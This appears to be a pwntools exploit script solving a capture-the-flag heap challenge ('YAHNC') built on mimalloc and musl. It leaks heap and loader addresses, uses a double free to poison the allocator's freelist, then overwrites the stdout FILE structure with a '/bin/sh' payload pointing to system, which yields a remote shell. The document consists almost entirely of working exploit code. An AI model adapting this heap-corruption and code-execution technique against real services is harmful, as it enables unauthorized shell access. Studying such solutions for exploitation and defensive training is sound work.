from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chal_patched"
context.binary = exe = ELF(_path, checksec=False)
lib = ELF("./libmimalloc.so.2.2", checksec=False)
ld = ELF("./ld-musl-x86_64.so.1", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def create(idx):
    sla(b'YAHNC> ', b'1')
    sla(b'Position? (0-15): ', str(idx).encode())

def _del(idx):
    sla(b'YAHNC> ', b'2')
    sla(b'Position? (0-15): ', str(idx).encode())

def read(idx):
    sla(b'YAHNC> ', b'3')
    sla(b'Position? (0-15): ', str(idx).encode())

def edit(idx, data):
    sla(b'YAHNC> ', b'4')
    sla(b'Position? (0-15): ', str(idx).encode())
    sa(b'Content? (127 max): ', data)

def main():
    create(0)
    read(0)
    chunk_base = int.from_bytes(chall.recv(6), 'little')
    log.info(f"Chunk base: {hex(chunk_base)}")
    for i in range(0x1f):
        create(i % 0x10)
    pause()
    _del(0)
    _del(1)
    _del(0)
    target = chunk_base - 0xff70
    create(0)
    edit(0, p(target) * (0x70 >> 3))
    create(1)
    create(0)
    create(0)
    mmap_base = chunk_base - 0x10100
    leak_ld = mmap_base + 0x110
    edit(0, p(leak_ld))
    create(1)
    read(1)
    chall.recv(8)
    ld.address = int.from_bytes(chall.recv(6), 'little') - 0xa4b28
    log.info(f"ld leak: {hex(ld.address)}")
    stdout = ld.address + 0xa2280
    payload = b'/bin/sh\x00' + p(0) * 2 + p(ld.address + 0x5f277)
    payload += p(0) * 5 + p(ld.sym['system'])
    edit(0, p(stdout))
    create(1)
    edit(1, payload)
    check()

if __name__ == "__main__":
    main()
